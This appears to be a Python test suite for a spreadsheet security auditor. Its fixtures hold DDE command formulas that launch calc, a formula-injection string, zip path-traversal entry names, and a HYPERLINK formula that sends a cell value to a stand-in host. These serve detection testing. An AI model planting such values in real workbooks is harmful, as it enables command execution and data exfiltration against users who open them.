"""Finding-code tests: every CB-### code fires on a precise fixture and
does not fire on its clean control."""

import json
import os
import unittest

import util  # noqa: F401  (sys.path bootstrap)
from util import MiniXlsx, run_cli, tmp_file


def audit_json(path, extra=()):
    code, out, err = run_cli("audit", path, "--json", path + ".json", *extra)
    with open(path + ".json", encoding="utf-8") as fh:
        report = json.load(fh)
    return code, report


def codes(report):
    return [f["code"] for f in report["findings"]]


def clean_rows():
    return [{"r": "A1", "t": "inlineStr", "is": "Header"},
            {"r": "B2", "f": "1+2", "v": "3"}]


class Findings(unittest.TestCase):

    def test_clean_control_audits_clean(self):
        wb = MiniXlsx()
        wb.sst = ["Header"]
        wb.sheet("Sales", clean_rows())
        path = wb.write(tmp_file())
        code, report = audit_json(path)
        self.assertEqual(code, 0)
        self.assertEqual(report["verdict"], "CLEAN")
        self.assertEqual(report["findings"], [])

    # CB-001 ------------------------------------------------------------

    def test_cb001_traversal(self):
        wb = MiniXlsx()
        wb.sheet("Sales", clean_rows())
        wb.extra_entries = [("../evil.txt", b"payload")]
        path = wb.write(tmp_file())
        code, report = audit_json(path)
        self.assertEqual(code, 1)
        self.assertIn("CB-001", codes(report))
        f = [f for f in report["findings"] if f["code"] == "CB-001"][0]
        self.assertEqual(f["severity"], "HIGH")
        self.assertIn("traversal", f["title"])

    def test_cb001_absolute_name(self):
        wb = MiniXlsx()
        wb.sheet("Sales", clean_rows())
        wb.extra_entries = [("/etc/evil", b"x")]
        path = wb.write(tmp_file())
        code, report = audit_json(path)
        self.assertIn("CB-001", codes(report))

    def test_cb001_duplicate_entry_names(self):
        wb = MiniXlsx()
        wb.sheet("Sales", clean_rows())
        wb.extra_entries = [("notes.txt", b"a"), ("notes.txt", b"b")]
        path = wb.write(tmp_file())
        code, report = audit_json(path)
        self.assertIn("CB-001", codes(report))
        f = [f for f in report["findings"] if f["code"] == "CB-001"][0]
        self.assertEqual(f["severity"], "MEDIUM")

    # CB-002 ------------------------------------------------------------

    def test_cb002_cfb_encrypted_refused(self):
        path = tmp_file(content=b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 8)
        code, report = audit_json(path)
        self.assertEqual(code, 2)
        self.assertTrue(report["refused"])
        self.assertIn("encrypted", report["refusal_reason"])

    def test_cb002_not_a_zip(self):
        path = tmp_file(content=b"this is a text file, not a workbook")
        code, report = audit_json(path)
        self.assertEqual(code, 2)
        self.assertIn("not a zip", report["refusal_reason"])

    def test_cb002_missing_content_types(self):
        wb = MiniXlsx()
        wb.sheet("Sales", clean_rows())
        wb.skip_parts = {"[Content_Types].xml"}
        path = wb.write(tmp_file())
        code, report = audit_json(path)
        self.assertEqual(code, 2)
        self.assertIn("Content_Types", report["refusal_reason"])

    def test_cb002_missing_workbook(self):
        wb = MiniXlsx()
        wb.sheet("Sales", clean_rows())
        wb.skip_parts = {"xl/workbook.xml"}
        path = wb.write(tmp_file())
        code, report = audit_json(path)
        self.assertEqual(code, 2)

    # CB-003 ------------------------------------------------------------

    def test_cb003_rels_missing(self):
        wb = MiniXlsx()
        wb.sheet("Sales", clean_rows())
        wb.skip_parts = {"xl/_rels/workbook.xml.rels"}
        path = wb.write(tmp_file())
        code, report = audit_json(path)
        self.assertIn("CB-003", codes(report))
        f = [f for f in report["findings"] if f["code"] == "CB-003"][0]
        self.assertEqual(f["severity"], "HIGH")

    def test_cb003_sheet_part_absent(self):
        wb = MiniXlsx()
        wb.sheet("Sales", clean_rows())
        wb.skip_parts = {"xl/worksheets/sheet1.xml"}
        path = wb.write(tmp_file())
        code, report = audit_json(path)
        self.assertIn("CB-003", codes(report))
        f = [f for f in report["findings"] if f["code"] == "CB-003"][0]
        self.assertIn("absent", f["title"])

    # CB-004 ------------------------------------------------------------

    def test_cb004_duplicate_sheet_name(self):
        wb = MiniXlsx()
        wb.sheet("Sales", clean_rows())
        wb.sheet("Sales", [{"r": "A1", "v": "2"}])
        path = wb.write(tmp_file())
        code, report = audit_json(path)
        self.assertIn("CB-004", codes(report))

    # CB-005 ------------------------------------------------------------

    def test_cb005_sst_out_of_range(self):
        wb = MiniXlsx()
        wb.sst = ["only"]
        wb.sheet("Sales", [{"r": "A1", "t": "s", "v": "99"}])
        path = wb.write(tmp_file())
        code, report = audit_json(path)
        self.assertIn("CB-005", codes(report))

    # CB-006 ------------------------------------------------------------

    def test_cb006_row_off_grid(self):
        wb = MiniXlsx()
        wb.sheet("Sales", [{"r": "A999999999", "v": "1"}])
        path = wb.write(tmp_file())
        code, report = audit_json(path)
        self.assertIn("CB-006", codes(report))

    def test_cb006_column_off_grid(self):
        wb = MiniXlsx()
        wb.sheet("Sales", [{"r": "XFE1", "v": "1"}])
        path = wb.write(tmp_file())
        code, report = audit_json(path)
        self.assertIn("CB-006", codes(report))

    def test_cb006_malformed_ref(self):
        wb = MiniXlsx()
        wb.sheet("Sales", [{"r": "1A", "v": "1"}])
        path = wb.write(tmp_file())
        code, report = audit_json(path)
        self.assertIn("CB-006", codes(report))

    # CB-007 ------------------------------------------------------------

    def test_cb007_oversized_formula(self):
        wb = MiniXlsx()
        wb.sheet("Sales", [{"r": "A1", "f": "1+" * 5000, "v": "1"}])
        path = wb.write(tmp_file())
        code, report = audit_json(path)
        self.assertIn("CB-007", codes(report))

    # CB-008 ------------------------------------------------------------

    def test_cb008_dde_cmd(self):
        wb = MiniXlsx()
        wb.sheet("Sales", [{"r": "A1", "f": "cmd|' /C calc'!A0",
                             "v": "0"}])
        path = wb.write(tmp_file())
        code, report = audit_json(path)
        self.assertIn("CB-008", codes(report))
        f = [f for f in report["findings"] if f["code"] == "CB-008"][0]
        self.assertEqual(f["severity"], "CRITICAL")

    def test_cb008_dde_excel_pipe(self):
        wb = MiniXlsx()
        wb.sheet("Sales", [{"r": "A1",
                             "f": "MSEXCEL|'..\\excel.exe'!A1"}])
        path = wb.write(tmp_file())
        code, report = audit_json(path)
        self.assertIn("CB-008", codes(report))

    # CB-009 ------------------------------------------------------------

    def test_cb009_webservice(self):
        wb = MiniXlsx()
        wb.sheet("Sales", [{"r": "A1",
                             "f": "WEBSERVICE(\"http://ex.i/\")"}])
        path = wb.write(tmp_file())
        code, report = audit_json(path)
        self.assertIn("CB-009", codes(report))

    def test_cb009_rtd(self):
        wb = MiniXlsx()
        wb.sheet("Sales", [{"r": "A1", "f": "RTD(\"ex\",1)"}])
        path = wb.write(tmp_file())
        code, report = audit_json(path)
        self.assertIn("CB-009", codes(report))

    # CB-010 ------------------------------------------------------------

    def test_cb010_hyperlink_plain(self):
        wb = MiniXlsx()
        wb.sheet("Sales", [{"r": "A1",
                             "f": "HYPERLINK(\"http://ex.i/a\",\"x\")"}])
        path = wb.write(tmp_file())
        code, report = audit_json(path)
        self.assertIn("CB-010", codes(report))
        f = [f for f in report["findings"] if f["code"] == "CB-010"][0]
        self.assertEqual(f["severity"], "MEDIUM")

    def test_cb010_hyperlink_exfil_concat(self):
        wb = MiniXlsx()
        wb.sheet("Sales", [{"r": "A1", "v": "4"},
                            {"r": "B2",
                             "f": "HYPERLINK(\"http://ex.i/p?c=\"&A1,"
                                   "\"pay\")"}])
        path = wb.write(tmp_file())
        code, report = audit_json(path)
        self.assertIn("CB-010", codes(report))
        f = [f for f in report["findings"] if f["code"] == "CB-010"][0]
        self.assertEqual(f["severity"], "HIGH")

    # CB-011 ------------------------------------------------------------

    def test_cb011_external_link_http(self):
        wb = MiniXlsx()
        wb.sheet("Sales", clean_rows())
        wb.external_targets = ["http://ex.i/feed.xlsx"]
        path = wb.write(tmp_file())
        code, report = audit_json(path)
        self.assertIn("CB-011", codes(report))
        f = [f for f in report["findings"] if f["code"] == "CB-011"][0]
        self.assertEqual(f["severity"], "HIGH")
        self.assertIn("http://ex.i/feed.xlsx", f["evidence"])

    def test_cb011_external_link_file(self):
        wb = MiniXlsx()
        wb.sheet("Sales", clean_rows())
        wb.external_targets = ["file://shared/books/ledger.xlsx"]
        path = wb.write(tmp_file())
        code, report = audit_json(path)
        self.assertIn("CB-011", codes(report))
        f = [f for f in report["findings"] if f["code"] == "CB-011"][0]
        self.assertEqual(f["severity"], "MEDIUM")

    def test_cb011_external_index_formula(self):
        wb = MiniXlsx()
        wb.sheet("Sales", [{"r": "A1", "f": "[1]Sheet1!A1"}])
        path = wb.write(tmp_file())
        code, report = audit_json(path)
        self.assertIn("CB-011", codes(report))

    # CB-012 ------------------------------------------------------------

    def test_cb012_spawn_shared_string(self):
        wb = MiniXlsx()
        wb.sst = ["=SUM(1,2)"]
        wb.sheet("Sales", [{"r": "A1", "t": "s", "v": "0"}])
        path = wb.write(tmp_file())
        code, report = audit_json(path)
        self.assertIn("CB-012", codes(report))

    def test_cb012_spawn_inline(self):
        wb = MiniXlsx()
        wb.sheet("Sales", [{"r": "A1", "t": "inlineStr",
                             "is": "+cmd /c calc"}])
        path = wb.write(tmp_file())
        code, report = audit_json(path)
        self.assertIn("CB-012", codes(report))

    def test_cb012_not_fired_on_formula_cell(self):
        wb = MiniXlsx()
        wb.sst = ["ok"]
        wb.sheet("Sales", [{"r": "A1", "t": "s", "v": "0"},
                           {"r": "B2", "f": "SUM(1,2)", "v": "3"}])
        path = wb.write(tmp_file())
        code, report = audit_json(path)
        self.assertNotIn("CB-012", codes(report))

    # CB-013 ------------------------------------------------------------

    def test_cb013_hidden_sheet_with_data(self):
        wb = MiniXlsx()
        wb.sheet("Sales", clean_rows())
        wb.sheet("Payout", [{"r": "A1", "v": "120000"},
                            {"r": "A2", "v": "98000"}],
                 hidden=True)
        path = wb.write(tmp_file())
        code, report = audit_json(path)
        self.assertIn("CB-013", codes(report))
        f = [f for f in report["findings"] if f["code"] == "CB-013"][0]
        self.assertEqual(f["severity"], "HIGH")
        self.assertIn("Payout", f["location"])

    def test_cb013_veryhidden_with_data(self):
        wb = MiniXlsx()
        wb.sheet("Sales", clean_rows())
        wb.sheet("Stash", [{"r": "A1", "v": "1"}], very_hidden=True)
        path = wb.write(tmp_file())
        code, report = audit_json(path)
        self.assertIn("CB-013", codes(report))

    def test_cb013_hidden_empty_no_finding(self):
        wb = MiniXlsx()
        wb.sheet("Sales", clean_rows())
        wb.sheet("Blank", [{"r": "A1"}], hidden=True)
        path = wb.write(tmp_file())
        code, report = audit_json(path)
        self.assertNotIn("CB-013", codes(report))

    # CB-014 ------------------------------------------------------------

    def test_cb014_invisible_style(self):
        wb = MiniXlsx()
        wb.sst = ["999"]
        wb.fonts = ["FFFFFFFF"]
        wb.fills = [("solid", "FFFFFFFF")]
        wb.xfs = [(0, 0)]
        wb.sheet("Ledger", [{"r": "A1", "t": "s", "v": "0", "s": "0"}])
        path = wb.write(tmp_file())
        code, report = audit_json(path)
        self.assertIn("CB-014", codes(report))
        f = [f for f in report["findings"] if f["code"] == "CB-014"][0]
        self.assertEqual(f["severity"], "HIGH")

    def test_cb014_contrast_control_no_finding(self):
        wb = MiniXlsx()
        wb.sst = ["999"]
        wb.fonts = ["FF000000"]
        wb.fills = [("solid", "FFFFFFFF")]
        wb.xfs = [(0, 0)]
        wb.sheet("Ledger", [{"r": "A1", "t": "s", "v": "0", "s": "0"}])
        path = wb.write(tmp_file())
        code, report = audit_json(path)
        self.assertNotIn("CB-014", codes(report))

    # CB-015 ------------------------------------------------------------

    def test_cb015_macro_present(self):
        wb = MiniXlsx()
        wb.sheet("Sales", clean_rows())
        wb.macro = True
        path = wb.write(tmp_file())
        code, report = audit_json(path)
        self.assertIn("CB-015", codes(report))
        f = [f for f in report["findings"] if f["code"] == "CB-015"][0]
        self.assertEqual(f["severity"], "HIGH")

    # CB-016 / CB-017 ------------------------------------------------------

    def test_cb016_hyperlink_rel(self):
        wb = MiniXlsx()
        wb.sheet("Sales", clean_rows())
        wb.sheet_hyperlinks = {"Sales": ["http://ex.i/promo"]}
        path = wb.write(tmp_file())
        code, report = audit_json(path)
        self.assertIn("CB-016", codes(report))
        f = [f for f in report["findings"] if f["code"] == "CB-016"][0]
        self.assertEqual(f["severity"], "LOW")

    def test_cb017_url_with_token(self):
        wb = MiniXlsx()
        wb.sheet("Sales", clean_rows())
        wb.sheet_hyperlinks = {
            "Sales": ["http://ex.i/p?token=abc123def456ghi789"]}
        path = wb.write(tmp_file())
        code, report = audit_json(path)
        self.assertIn("CB-017", codes(report))
        f = [f for f in report["findings"] if f["code"] == "CB-017"][0]
        self.assertEqual(f["severity"], "HIGH")

    # CB-018 ------------------------------------------------------------

    def test_cb018_provenance(self):
        wb = MiniXlsx()
        wb.sheet("Sales", clean_rows())
        wb.docprops = {"creator": "Payroll Bot",
                       "lastModifiedBy": "ops",
                       "modified": "2026-12-28T09:00:00Z"}
        path = wb.write(tmp_file())
        code, report = audit_json(path)
        self.assertIn("CB-018", codes(report))
        f = [f for f in report["findings"] if f["code"] == "CB-018"][0]
        self.assertEqual(f["severity"], "INFO")
        self.assertEqual(report["provenance"]["creator"], "Payroll Bot")


if __name__ == "__main__":
    unittest.main()
